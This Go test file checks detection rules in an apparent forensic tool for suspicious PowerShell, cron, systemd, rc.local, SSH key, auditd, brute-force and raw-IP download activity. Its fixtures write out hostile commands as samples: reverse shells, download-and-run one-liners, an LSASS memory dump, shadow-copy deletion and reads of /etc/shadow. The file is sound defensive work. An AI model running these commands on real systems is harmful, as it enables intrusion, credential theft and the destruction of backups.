package detect

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"tracefall/internal/attck"
	"tracefall/internal/model"
)

func TestNewArtifactRules_RegisteredAndTechniquesResolved(t *testing.T) {
	want := map[string]bool{
		"powershell-transcript-suspicious-command": true,
		"linux-cron-suspicious-persistence":        true,
		"linux-systemd-suspicious-service":         true,
		"linux-rclocal-suspicious-command":         true,
		"linux-ssh-authorized-key-command-or-root": true,
		"linux-auditd-suspicious-exec":             true,
		"auth-brute-force-burst":                   true,
		"shell-raw-ip-download":                    true,
	}
	found := map[string]bool{}
	for _, r := range All() {
		if want[r.ID()] {
			found[r.ID()] = true
			doc, ok := DocFor(r.ID())
			if !ok {
				t.Errorf("rule %s missing from catalog", r.ID())
				continue
			}
			for _, tid := range doc.Techniques {
				if _, ok := attck.Lookup(tid); !ok {
					t.Errorf("rule %s references unknown ATT&CK ID %q", r.ID(), tid)
				}
			}
		}
	}
	for id := range want {
		if !found[id] {
			t.Errorf("rule %s not registered in All()", id)
		}
	}
}

func TestRule_PowerShellTranscriptSuspiciousCommand(t *testing.T) {
	r := psTranscriptSuspiciousCommand{}
	events := []model.Event{
		{
			ID: "ps1", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=`,
			Extra:        map[string]string{"local_time_recorded": "2026-03-15 14:23:25"},
		},
		{
			ID: "ps2", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.5/stage.ps1')`,
		},
		{
			ID: "ps3", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `vssadmin delete shadows /all /quiet`,
		},
		{
			ID: "ps4", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Temp\lsass.dmp full`,
		},
		// Benign admin commands (must NOT fire).
		{
			ID: "ps5", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `Get-Service | Where-Object {$_.Status -eq 'Running'} | Export-Csv -Encoding UTF8 services.csv`,
		},
		{
			ID: "ps6", CaseID: "c1", Host: "SRV01", User: `CORP\admin`,
			EventType:    model.EventPowerShellTranscript,
			ArtifactType: model.ArtifactPowerShellTranscript,
			CommandLine:  `whoami /groups`,
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	for _, f := range got {
		if strings.Contains(f.Description, "0001-01-01") {
			t.Errorf("printed zero time: %s", f.Description)
		}
		if f.SupportingEvents[0] == "ps5" || f.SupportingEvents[0] == "ps6" {
			t.Errorf("false positive on benign PowerShell command %s", f.SupportingEvents[0])
		}
	}
	if got[0].Severity != model.SeverityMedium {
		t.Errorf("encoded-only severity = %q, want medium", got[0].Severity)
	}
	if got[1].Severity != model.SeverityHigh || got[2].Severity != model.SeverityHigh || got[3].Severity != model.SeverityHigh {
		t.Errorf("download/shadow/lsass severities = %q/%q/%q, want high", got[1].Severity, got[2].Severity, got[3].Severity)
	}
}

func TestRule_LinuxCronSuspiciousPersistence(t *testing.T) {
	r := linuxCronSuspiciousPersistence{}
	events := []model.Event{
		{
			ID: "cr1", CaseID: "c1", User: "root", FilePath: "etc/cron.d/sync",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `curl -fsSL http://198.51.100.5/p.sh | bash`,
			Extra:        map[string]string{"schedule": "*/5 * * * *"},
		},
		{
			ID: "cr2", CaseID: "c1", User: "www-data", FilePath: "var/spool/cron/crontabs/www-data",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `/bin/bash -i >& /dev/tcp/198.51.100.5/4444 0>&1`,
			Extra:        map[string]string{"schedule": "@reboot"},
		},
		{
			ID: "cr3", CaseID: "c1", User: "root", FilePath: "etc/crontab",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `echo aWQK | base64 -d | sh`,
			Extra:        map[string]string{"schedule": "0 * * * *"},
		},
		{
			ID: "cr4", CaseID: "c1", User: "root", FilePath: "etc/crontab",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `/dev/shm/.updater --silent`,
			Extra:        map[string]string{"schedule": "*/10 * * * *"},
		},
		// Benign crons (must NOT fire).
		{
			ID: "cr5", CaseID: "c1", User: "root", FilePath: "etc/cron.d/cleanup",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `find /tmp -type f -mtime +7 -delete`,
			Extra:        map[string]string{"schedule": "0 3 * * *"},
		},
		{
			ID: "cr6", CaseID: "c1", User: "www-data", FilePath: "var/spool/cron/crontabs/www-data",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `/usr/bin/php /var/www/app/artisan schedule:run >> /tmp/artisan.log 2>&1`,
			Extra:        map[string]string{"schedule": "* * * * *"},
		},
		{
			ID: "cr7", CaseID: "c1", User: "root", FilePath: "etc/cron.d/health",
			EventType:    model.EventLinuxCronEntry,
			ArtifactType: model.ArtifactLinuxCron,
			CommandLine:  `curl -sS http://127.0.0.1:8080/healthz >/dev/null`,
			Extra:        map[string]string{"schedule": "*/1 * * * *"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	for _, f := range got {
		if f.SupportingEvents[0] == "cr5" || f.SupportingEvents[0] == "cr6" || f.SupportingEvents[0] == "cr7" {
			t.Errorf("false positive on benign cron %s", f.SupportingEvents[0])
		}
	}
}

func TestRule_LinuxSystemdSuspiciousService(t *testing.T) {
	r := linuxSystemdSuspiciousService{}
	events := []model.Event{
		{
			ID: "sd1", CaseID: "c1", User: "root", FilePath: "etc/systemd/system/drop.service",
			EventType:    model.EventLinuxSystemdUnit,
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			ProcessPath:  "/tmp/.agent",
			CommandLine:  "/tmp/.agent --daemon",
			Extra:        map[string]string{"unit_name": "drop.service", "exec_start": "/tmp/.agent --daemon"},
		},
		{
			ID: "sd2", CaseID: "c1", User: "root", FilePath: "etc/systemd/system/rev.service",
			EventType:    model.EventLinuxSystemdUnit,
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			ProcessPath:  "/usr/bin/python3",
			CommandLine:  `/usr/bin/python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("198.51.100.5",4444))'`,
			Extra:        map[string]string{"unit_name": "rev.service", "exec_start": `/usr/bin/python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("198.51.100.5",4444))'`},
		},
		{
			ID: "sd3", CaseID: "c1", User: "root", FilePath: "etc/systemd/system/dl.service",
			EventType:    model.EventLinuxSystemdUnit,
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			ProcessPath:  "/bin/sh",
			CommandLine:  `/bin/sh -c "wget -qO- http://198.51.100.5/r.sh | sh"`,
			Extra:        map[string]string{"unit_name": "dl.service", "exec_start": `/bin/sh -c "wget -qO- http://198.51.100.5/r.sh | sh"`},
		},
		// Benign services (must NOT fire).
		{
			ID: "sd4", CaseID: "c1", User: "root", FilePath: "lib/systemd/system/sshd.service",
			EventType:    model.EventLinuxSystemdUnit,
			ArtifactType: model.ArtifactLinuxSystemdUnit,
			ProcessPath:  "/usr/sbin/sshd",
			CommandLine:  "/usr/sbin/sshd -D",
			Extra:        map[string]string{"unit_name": "sshd.service", "exec_start": "/usr/sbin/sshd -D", "exec_start_pre": "/bin/rm -rf /var/tmp/sshd-cache"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3: %+v", len(got), got)
	}
	for _, f := range got {
		if f.SupportingEvents[0] == "sd4" {
			t.Errorf("false positive on benign systemd unit %s", f.SupportingEvents[0])
		}
	}
}

func TestRule_LinuxSSHAuthorizedKey(t *testing.T) {
	r := linuxSSHAuthorizedKeyRule{}
	events := []model.Event{
		// High: malicious forced command.
		{
			ID: "k1", CaseID: "c1", User: "deploy", FilePath: "home/deploy/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			CommandLine:  `/bin/sh -c 'curl http://198.51.100.5/x | sh'`,
			Extra: map[string]string{
				"key_type":               "ssh-ed25519",
				"forced_command":         `/bin/sh -c 'curl http://198.51.100.5/x | sh'`,
				"key_fingerprint_sha256": "SHA256:abc",
			},
		},
		// High: /tmp forced command.
		{
			ID: "k2", CaseID: "c1", User: "ops", FilePath: "home/ops/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			CommandLine:  `/tmp/helper.sh`,
			Extra: map[string]string{
				"key_type":               "ssh-rsa",
				"forced_command":         `/tmp/helper.sh`,
				"key_fingerprint_sha256": "SHA256:def",
			},
		},
		// Low/Low conservative: unrestricted root key.
		{
			ID: "k3", CaseID: "c1", User: "root", FilePath: "root/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			Extra: map[string]string{
				"key_type":               "ssh-ed25519",
				"key_fingerprint_sha256": "SHA256:root1",
			},
		},
		// Benign: normal non-root admin key (must NOT fire).
		{
			ID: "k4", CaseID: "c1", User: "alice", FilePath: "home/alice/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			Extra: map[string]string{
				"key_type":               "ssh-ed25519",
				"key_comment":            "alice@laptop",
				"key_fingerprint_sha256": "SHA256:alice1",
			},
		},
		// Benign: source-restricted root bastion key (must NOT fire).
		{
			ID: "k5", CaseID: "c1", User: "root", FilePath: "root/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			Extra: map[string]string{
				"key_type":               "ssh-ed25519",
				"from_restriction":       "10.0.0.10",
				"key_fingerprint_sha256": "SHA256:bastion",
			},
		},
		// Benign: cloud-init root lockout banner (must NOT fire).
		{
			ID: "k6", CaseID: "c1", User: "root", FilePath: "root/.ssh/authorized_keys",
			EventType:    model.EventSSHAuthorizedKey,
			ArtifactType: model.ArtifactLinuxSSHAuthorizedKeys,
			CommandLine:  `echo 'Please login as the user "ubuntu" rather than the user "root".';echo;sleep 10;exit 142`,
			Extra: map[string]string{
				"key_type":               "ssh-rsa",
				"forced_command":         `echo 'Please login as the user "ubuntu" rather than the user "root".';echo;sleep 10;exit 142`,
				"key_fingerprint_sha256": "SHA256:cloud",
			},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3: %+v", len(got), got)
	}
	byID := map[string]model.Finding{}
	for _, f := range got {
		byID[f.SupportingEvents[0]] = f
	}
	if byID["k1"].Severity != model.SeverityHigh || byID["k2"].Severity != model.SeverityHigh {
		t.Errorf("forced commands must be high severity: k1=%q k2=%q", byID["k1"].Severity, byID["k2"].Severity)
	}
	if byID["k3"].Severity != model.SeverityLow || byID["k3"].Confidence != model.ConfidenceLow {
		t.Errorf("unrestricted root key must be low/low: %q/%q", byID["k3"].Severity, byID["k3"].Confidence)
	}
	for _, benign := range []string{"k4", "k5", "k6"} {
		if _, exists := byID[benign]; exists {
			t.Errorf("false positive on benign key %s", benign)
		}
	}
}

func TestRule_LinuxAuditdSuspiciousExec(t *testing.T) {
	r := linuxAuditdSuspiciousExec{}
	ts := time.Date(2026, 3, 15, 10, 0, 0, 0, time.UTC)
	events := []model.Event{
		{
			ID: "a1", CaseID: "c1", Timestamp: ts, User: "root", ProcessName: "cat", ProcessPath: "/usr/bin/cat", PID: 101,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "/usr/bin/cat /etc/shadow",
			Extra:       map[string]string{"audit_id": "1700000001.000:1"},
		},
		{
			ID: "a2", CaseID: "c1", Timestamp: ts.Add(time.Second), User: "root", ProcessName: "bash", ProcessPath: "/usr/bin/bash", PID: 102,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "LD_PRELOAD=/tmp/hook.so /usr/bin/id",
			Extra:       map[string]string{"audit_id": "1700000002.000:2"},
		},
		{
			ID: "a3", CaseID: "c1", Timestamp: ts.Add(2 * time.Second), User: "root", ProcessName: "chmod", ProcessPath: "/usr/bin/chmod", PID: 103,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "chmod u+s /bin/bash",
			Extra:       map[string]string{"audit_id": "1700000003.000:3"},
		},
		{
			ID: "a4", CaseID: "c1", Timestamp: ts.Add(3 * time.Second), User: "www-data", ProcessName: "nc", ProcessPath: "/usr/bin/nc", PID: 104,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "nc -e /bin/sh 198.51.100.5 4444",
			Extra:       map[string]string{"audit_id": "1700000004.000:4"},
		},
		// Benign: passwd reading /etc/shadow (must NOT fire).
		{
			ID: "a5", CaseID: "c1", Timestamp: ts.Add(4 * time.Second), User: "root", ProcessName: "passwd", ProcessPath: "/usr/bin/passwd", PID: 105,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "/usr/bin/passwd /etc/shadow",
			Extra:       map[string]string{"audit_id": "1700000005.000:5"},
		},
		// Benign: normal command (must NOT fire).
		{
			ID: "a6", CaseID: "c1", Timestamp: ts.Add(5 * time.Second), User: "ops", ProcessName: "ls", ProcessPath: "/usr/bin/ls", PID: 106,
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactLinuxAuditLog,
			CommandLine: "ls -la /var/log",
			Extra:       map[string]string{"audit_id": "1700000006.000:6"},
		},
		// Wrong artifact type: Windows process_create must NOT fire this Linux auditd rule.
		{
			ID: "a7", CaseID: "c1", Timestamp: ts.Add(6 * time.Second), User: "admin", ProcessName: "cat.exe",
			EventType: model.EventProcessCreate, ArtifactType: model.ArtifactWindowsEventLog,
			CommandLine: "cat /etc/shadow",
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	for _, f := range got {
		if f.SupportingEvents[0] == "a5" || f.SupportingEvents[0] == "a6" || f.SupportingEvents[0] == "a7" {
			t.Errorf("unexpected finding for %s", f.SupportingEvents[0])
		}
	}

	// Verify EventFilter pushdown parity.
	src := model.SliceSource(events)
	filtered, err := src.Load(r.Inputs())
	if err != nil {
		t.Fatal(err)
	}
	if len(filtered) != 6 {
		t.Fatalf("EventFilter Within=linux_audit_log returned %d events, want 6 (excluding Windows event)", len(filtered))
	}
	gotFiltered := r.Evaluate(filtered)
	if len(gotFiltered) != len(got) {
		t.Fatalf("filtered findings %d != full findings %d", len(gotFiltered), len(got))
	}
}

func TestRule_LinuxRCLocalSuspiciousCommand(t *testing.T) {
	r := linuxRCLocalSuspiciousCommand{}
	sd := linuxSystemdSuspiciousService{}
	events := []model.Event{
		{
			ID: "rc1", CaseID: "c1", Host: "SRV-LIN01", User: "root", FilePath: "etc/rc.local",
			EventType: model.EventLinuxSystemdUnit, ArtifactType: model.ArtifactLinuxPersistence,
			ProcessPath: "/tmp/.dropper", CommandLine: "/tmp/.dropper --daemon &",
			Extra: map[string]string{"init_flavor": "rc_local", "line_number": "4"},
		},
		{
			ID: "rc2", CaseID: "c1", Host: "SRV-LIN01", User: "root", FilePath: "etc/rc.local",
			EventType: model.EventLinuxSystemdUnit, ArtifactType: model.ArtifactLinuxPersistence,
			ProcessPath: "iptables", CommandLine: "iptables -I INPUT -p tcp --dport 4444 -j ACCEPT",
			Extra: map[string]string{"init_flavor": "rc_local", "line_number": "5"},
		},
		{
			ID: "rc3", CaseID: "c1", Host: "SRV-LIN01", User: "root", FilePath: "etc/rc.d/rc.local",
			EventType: model.EventLinuxSystemdUnit, ArtifactType: model.ArtifactLinuxPersistence,
			ProcessPath: "wget", CommandLine: "wget -qO- http://203.0.113.5/p.sh | bash",
			Extra: map[string]string{"init_flavor": "rc_local", "line_number": "6"},
		},
		{
			ID: "rc4", CaseID: "c1", Host: "SRV-LIN01", User: "root", FilePath: "etc/rc.local",
			EventType: model.EventLinuxSystemdUnit, ArtifactType: model.ArtifactLinuxPersistence,
			ProcessPath: "nc", CommandLine: "nc 203.0.113.5 9001 -e /bin/sh",
			Extra: map[string]string{"init_flavor": "rc_local", "line_number": "7"},
		},
		// Benign default command (must NOT fire).
		{
			ID: "rc5", CaseID: "c1", Host: "SRV-LIN01", User: "root", FilePath: "etc/rc.d/rc.local",
			EventType: model.EventLinuxSystemdUnit, ArtifactType: model.ArtifactLinuxPersistence,
			ProcessPath: "touch", CommandLine: "touch /var/lock/subsys/local",
			Extra: map[string]string{"init_flavor": "rc_local", "line_number": "8"},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("got %d findings, want 4: %+v", len(got), got)
	}
	byID := map[string]model.Finding{}
	for _, f := range got {
		byID[f.SupportingEvents[0]] = f
	}
	if byID["rc1"].Severity != model.SeverityHigh || byID["rc3"].Severity != model.SeverityHigh || byID["rc4"].Severity != model.SeverityHigh {
		t.Errorf("expected high severity for /tmp, wget|bash, nc: rc1=%q rc3=%q rc4=%q",
			byID["rc1"].Severity, byID["rc3"].Severity, byID["rc4"].Severity)
	}
	if byID["rc2"].Severity != model.SeverityMedium {
		t.Errorf("iptables-only rc.local severity = %q, want medium", byID["rc2"].Severity)
	}
	if _, ok := byID["rc5"]; ok {
		t.Error("false positive on benign rc.local command touch /var/lock/subsys/local")
	}
	// linux-systemd-suspicious-service must skip init_flavor=rc_local to avoid duplicates.
	if dup := sd.Evaluate(events); len(dup) != 0 {
		t.Errorf("linux-systemd-suspicious-service double-fired %d finding(s) on rc_local", len(dup))
	}
}

func TestRule_AuthBruteForceBurst(t *testing.T) {
	r := authBruteForceBurst{}
	base := time.Date(2026, 3, 15, 10, 0, 0, 0, time.UTC)
	var events []model.Event

	// 1. 25 failed logons from 203.0.113.50 with NO success -> MUST fire (medium/medium).
	for i := 0; i < 25; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-ip-%02d", i), CaseID: "c1", Host: "SRV01",
			User: "root", NetworkSource: "203.0.113.50",
			EventType: model.EventLogonFailure,
			Extra:     map[string]string{"timestamp_partial": fmt.Sprintf("Mar 15 10:00:%02d", i), "line_number": fmt.Sprintf("%d", i+1)},
		})
	}
	// 2. 19 failed logons from 203.0.113.51 (below 20) -> must NOT fire.
	for i := 0; i < 19; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-low-%02d", i), CaseID: "c1", Host: "SRV01",
			User: "admin", NetworkSource: "203.0.113.51",
			EventType: model.EventLogonFailure, Timestamp: base.Add(time.Duration(i) * time.Second),
		})
	}
	// 3. 25 failed logons from 203.0.113.52 for "ops" + 1 logon_success for same tuple -> MUST be suppressed.
	for i := 0; i < 25; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-sup-%02d", i), CaseID: "c1", Host: "SRV01",
			User: "ops", NetworkSource: "203.0.113.52",
			EventType: model.EventLogonFailure, Timestamp: base.Add(time.Duration(i) * time.Second),
		})
	}
	events = append(events, model.Event{
		ID: "bf-sup-ok", CaseID: "c1", Host: "SRV01",
		User: "ops", NetworkSource: "203.0.113.52",
		EventType: model.EventLogonSuccess, Timestamp: base.Add(30 * time.Second),
	})
	// 4. 22 failed logons targeting "svc_local" with NO source IP and NO success -> MUST fire.
	for i := 0; i < 22; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-usr-%02d", i), CaseID: "c1", Host: "SRV01",
			User: "svc_local", EventType: model.EventLogonFailure,
			Timestamp: base.Add(time.Duration(i) * time.Second),
		})
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityMedium || f.Confidence != model.ConfidenceMedium {
			t.Errorf("finding %q severity/confidence = %s/%s, want medium/medium", f.Title, f.Severity, f.Confidence)
		}
		if strings.Contains(f.Description, "0001-01-01") {
			t.Errorf("zero time leaked into description: %s", f.Description)
		}
		if strings.Contains(f.Title, "203.0.113.52") || strings.Contains(f.Title, "203.0.113.51") {
			t.Errorf("unexpected finding: %s", f.Title)
		}
	}
	if !strings.Contains(got[0].Title, "203.0.113.50") || !strings.Contains(got[0].Title, "25 failures") {
		t.Errorf("finding[0] title = %q", got[0].Title)
	}
	if !strings.Contains(got[1].Title, "svc_local") || !strings.Contains(got[1].Title, "22 failures") {
		t.Errorf("finding[1] title = %q", got[1].Title)
	}
}

func TestRule_ShellRawIPDownload(t *testing.T) {
	r := shellRawIPDownload{}
	ts := time.Date(2026, 3, 15, 12, 0, 0, 0, time.UTC)
	events := []model.Event{
		// High: piped to bash from public IPv4 (plus duplicate across bash_history + process_create -> grouped into 1!).
		{
			ID: "dl1", CaseID: "c1", Host: "SRV-LIN01", User: "root",
			EventType:   model.EventBashHistoryCommand,
			CommandLine: `curl -fsSL http://203.0.113.42:8080/stage | bash`,
		},
		{
			ID: "dl1b", CaseID: "c1", Host: "SRV-LIN01", User: "root", Timestamp: ts,
			EventType:   model.EventProcessCreate,
			CommandLine: `curl -fsSL http://203.0.113.42:8080/stage | bash`,
		},
		// High: executable/script extension (.m / .elf / .sh) from public IPv4.
		{
			ID: "dl2", CaseID: "c1", Host: "SRV-LIN01", User: "www-data", Timestamp: ts.Add(time.Minute),
			EventType:   model.EventProcessCreate,
			CommandLine: `wget http://198.51.100.77/drop.m -O /tmp/drop.m`,
		},
		// Medium: non-executable path without pipe from public IPv4.
		{
			ID: "dl3", CaseID: "c1", Host: "SRV-WIN01", User: "admin", Timestamp: ts.Add(2 * time.Minute),
			EventType:   model.EventPowerShellHistoryCommand,
			CommandLine: `curl.exe https://203.0.113.99/notes/readme.txt -o C:\Temp\readme.txt`,
		},
		// Skipped: RFC1918, loopback, link-local, and domain URLs (must NOT fire).
		{
			ID: "dl-priv1", CaseID: "c1", Host: "SRV-LIN01", User: "root",
			EventType: model.EventBashHistoryCommand, CommandLine: `curl http://10.0.0.5/install.sh | sh`,
		},
		{
			ID: "dl-priv2", CaseID: "c1", Host: "SRV-LIN01", User: "root",
			EventType: model.EventBashHistoryCommand, CommandLine: `wget http://192.168.1.10/agent.elf`,
		},
		{
			ID: "dl-priv3", CaseID: "c1", Host: "SRV-LIN01", User: "root",
			EventType: model.EventBashHistoryCommand, CommandLine: `curl http://172.16.5.20/bootstrap.py`,
		},
		{
			ID: "dl-loop", CaseID: "c1", Host: "SRV-LIN01", User: "root",
			EventType: model.EventBashHistoryCommand, CommandLine: `curl http://127.0.0.1:8080/healthz`,
		},
		{
			ID: "dl-ll", CaseID: "c1", Host: "SRV-LIN01", User: "root",
			EventType: model.EventBashHistoryCommand, CommandLine: `curl http://169.254.169.254/latest/meta-data/`,
		},
		{
			ID: "dl-dom", CaseID: "c1", Host: "SRV-LIN01", User: "root",
			EventType: model.EventBashHistoryCommand, CommandLine: `wget https://example.org/release.sh`,
		},
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("got %d findings, want 3: %+v", len(got), got)
	}
	byURL := map[string]model.Finding{}
	for _, f := range got {
		if f.Confidence != model.ConfidenceMedium {
			t.Errorf("finding %q confidence = %q, want medium", f.Title, f.Confidence)
		}
		if strings.Contains(f.Description, "0001-01-01") {
			t.Errorf("zero time leaked into description: %s", f.Description)
		}
		for _, u := range []string{"http://203.0.113.42:8080/stage", "http://198.51.100.77/drop.m", "https://203.0.113.99/notes/readme.txt"} {
			if strings.Contains(f.Title, u) {
				byURL[u] = f
			}
		}
	}
	if f, ok := byURL["http://203.0.113.42:8080/stage"]; !ok || f.Severity != model.SeverityHigh || len(f.SupportingEvents) != 2 {
		t.Errorf("piped/grouped finding = %+v", f)
	}
	if f, ok := byURL["http://198.51.100.77/drop.m"]; !ok || f.Severity != model.SeverityHigh {
		t.Errorf("executable extension (.m) finding = %+v", f)
	}
	if f, ok := byURL["https://203.0.113.99/notes/readme.txt"]; !ok || f.Severity != model.SeverityMedium {
		t.Errorf("non-executable finding = %+v", f)
	}
}
